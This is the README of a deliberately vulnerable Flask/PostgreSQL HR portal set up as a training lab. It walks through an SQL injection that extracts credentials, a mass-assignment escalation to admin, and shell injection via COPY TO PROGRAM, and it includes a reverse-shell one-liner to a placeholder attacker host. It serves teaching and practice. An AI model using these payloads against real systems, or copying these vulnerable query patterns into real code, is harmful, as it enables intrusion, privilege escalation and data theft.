# HR Portal — PostgreSQL Attack Lab (Topic 12)

A Flask + PostgreSQL staff portal with **three intentional vulnerabilities**, chained in the
classic order *Anonymous → User → Admin → RCE*. All data is synthetic.

```text
Browser ── 127.0.0.1:5000 ──> web (Flask/gunicorn, container)
                                   │ psycopg (3 least-privilege roles)
PyCharm ── JDBC 127.0.0.1:55432 ─> db  (PostgreSQL 18, container atcsdl)
```

## Vulnerability chain

| # | Vulnerability | Location (source) | Sink |
|---|---------------|-------------------|------|
| 1 | **SQL Injection** (anon → user) | `hrapp/__init__.py` route `/login` | String-built feedback query |
| 2 | **Mass Assignment** (user → admin) | `hrapp/__init__.py` route `/api/profile` → `app.update_own_profile` | SECURITY DEFINER function accepts a `role` key |
| 3 | **RCE** (admin) | `hrapp/__init__.py` route `/admin/export` | `COPY ... TO PROGRAM` |

Each vulnerability runs under **its own least-privilege PostgreSQL role**
(`app_login`, `app_profile`, `app_report`), so the blast radius of every exploit is bounded to
the nature of the bug — this is a *database attack* in the DBMS top-10 sense.

> The source deliberately contains **no comments pointing at the bugs**. Every query is plain,
> natural-looking SQL; the vulnerabilities are real but unmarked, as they would be in the wild.

---

## Run the lab — one command

```bash
cd /mnt/a/atcsdl/lab
cp .env.example .env            # set POSTGRES_PASSWORD, leave the rest blank
docker compose up -d --build
```

`docker compose up` will:
1. start PostgreSQL 18 (container `atcsdl`, host port `127.0.0.1:55432`);
2. wait for the DB to be healthy, then the `web` container runs `labctl init` + `labctl seed`
   (schema `app`, 3 roles, sample data, the `test` account, the reserved `admin` identity);
3. serve Flask (gunicorn) at **http://127.0.0.1:5000**.

No manual `run.py`. Watch the provisioning logs:

```bash
docker compose logs -f web
```

The `test` account and its password are written to `demo_accounts.local.md` (gitignored).

### PyCharm Database connection

PostgreSQL data source: host `127.0.0.1`, port `55432`, database `atcsdl`,
user `tuannguyen`, password = `POSTGRES_PASSWORD` from `.env`.

### Run Flask locally (optional)

The DB still runs in the container; only Flask runs from your machine:

```bash
python -m labctl prepare     # generate .env.runtime / .env.bootstrap / .env.seed from .env
python run.py                # http://127.0.0.1:5000
```

### Tests

```bash
LAB_TESTS=1 python -m pytest -q     # integration tests; requires the containers running
```

---

## Reproducing the chain

### Step 1 — SQL Injection at `/login`

After the canonical credential check fails, the server runs a second *feedback* query that is
built by string concatenation. The username crosses straight into the SQL text
(`hrapp/__init__.py`):

```python
query = ("SELECT NULL AS result FROM app.employees "
         f"WHERE username = '{username}' AND status = 'active'")
feedback = db.query('app_login', query, one=True)
```

**Time-based recon** (only on `/login`) — detect the injection:

```
username:  ' OR (SELECT 1 FROM pg_sleep(10))=1 -- 
password:  anything
→ the response comes back after ~10s ⇒ SQL injection present
```

**Union-based** — extract `username:password` pairs (collapsed to one row with `string_agg`,
because the feedback query selects a single column):

```
username:  ' UNION SELECT string_agg(username || ':' || password, ',') FROM app.employees WHERE username='test' -- 
password:  anything
→ the error line shows: "Thông tin đăng nhập cho test:<base64> không chính xác."
```

Passwords are `base64(plaintext)` → base64-decode, then **log in for real** as `test`
(which grants a Flask session). The injection only reads data; it does not create a session.

```bash
echo '<base64>' | base64 -d        # -> the test password
```

### Step 2 — Mass Assignment privilege escalation (user → admin)

The profile form submits JSON. Add a `role` field to escalate. The SECURITY DEFINER function
updates whatever submitted keys appear in its list — and `role` is in that list, with no
separate authorization (`migrations/001_schema.sql`):

```sql
FOR k IN SELECT jsonb_object_keys(fields) LOOP
    IF k IN ('name', 'department', 'email', 'phone', 'role') THEN
        EXECUTE format('UPDATE app.employees SET %I = $1 WHERE id = $2', k)
            USING fields->>k, p_employee;
    END IF;
END LOOP;
```

The route itself looks like an ordinary profile save and returns nothing special
(`next_url` is always `/profile`), so escalation is **silent**:

```
POST /api/profile   (logged in, Content-Type: application/json)
{"role": "admin"}
→ response: {"message": "Đã cập nhật hồ sơ.", "next_url": "/profile"}
```

Confirm success by reloading (the "Quản trị nhân sự" menu appears) or requesting `/admin`
(was `403`, now `200`). From a browser console:

```js
fetch('/api/profile', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': document.querySelector('meta[name="csrf-token"]').content
  },
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

`app_profile` has **no** direct UPDATE on the `role` column; only the definer function can write
it, and only for the employee in the current session.

### Step 3 — RCE via the report export (`COPY ... TO PROGRAM`)

Admin has exactly one action: export the HR directory. The client-supplied `label` is
interpolated into a shell command that PostgreSQL runs via `COPY ... TO PROGRAM`
(`hrapp/__init__.py`):

```python
command = f'sh -c "{label}" > /tmp/hr_export.txt 2>&1'
conn.execute(f"COPY ({selection}) TO PROGRAM '{command}'")
```

The `label` sits inside the double quotes of an inner `sh -c "..."`, so anything the attacker
types runs as a shell command — and because the server appends `> /tmp/hr_export.txt 2>&1` to
that inner shell, **everything the injected commands print is captured into a fixed file the
server chooses**. The attacker never has to know, guess, or supply any path. The only input
filter rejects newlines and NUL and caps `label` at 120 chars.

**Command output is reflected into the downloaded file.** After running the program, the route
reads `/tmp/hr_export.txt` back through `COPY ... FROM PROGRAM` and streams it as the download:

```python
conn.execute('CREATE TEMP TABLE export_body (line text) ON COMMIT DROP')
conn.execute("COPY export_body FROM PROGRAM "
             "'cat /tmp/hr_export.txt 2>/dev/null || true' WITH (FORMAT text)")
with conn.cursor().copy('COPY export_body TO STDOUT') as copy:
    content = b''.join(bytes(block) for block in copy)
```

**Payload** — just `label` field of the export form. A leading `:` (shell no-op) keeps the
output clean; `;` chains the real command:

```
:; id
```

The downloaded file then contains, straight back over HTTP:

```
uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert)
```

Any command works the same way — no path, no `$IFS`, no escaping:

```
:; cat /etc/passwd
:; uname -a; whoami
```

Only the PostgreSQL container executes the command (as the `postgres` OS user, uid 999); Flask
never launches a shell. `app_report` holds only `SELECT` on the reporting view plus
`pg_execute_server_program` and `TEMPORARY`.

> Reflection is `FORMAT text`, fine for printable output. For binary output, base64 it first
> (`:; cat /some/file | base64`) and decode locally. For a fully interactive session, use a
> reverse shell to a listener instead (`:; bash -i >& /dev/tcp/ATTACKER/4444 0>&1`).

---

## Layout

```
hrapp/              Flask app (routes + the 3 vulnerabilities), config, db helper, templates, static
migrations/         001_schema.sql — schemas app + reporting, 3 roles, least-privilege grants
labctl/             CLI: prepare | init | seed | check
docker/entrypoint.sh        Web container: provision the DB, then run Flask
compose.yaml        2 services: db (PostgreSQL) + web (Flask)
tests/              Integration tests reproducing all 3 vulnerabilities + least-privilege checks
```

### Database (lean, complete)

- Schema `app`: table `employees` (holds the `role` column), `admin` (reserved identity,
  blank, no password), `lab_state`; function `update_own_profile` (step 2 sink).
- Schema `reporting`: view `employee_directory_report` (source for the step 3 export).
- 3 least-privilege login roles: `app_login` (login + reads), `app_profile` (executes the
  definer function only), `app_report` (reads the view + `pg_execute_server_program`).

## Reset

```bash
docker compose down -v && docker compose up -d --build   # wipe the DB, rebuild clean
```
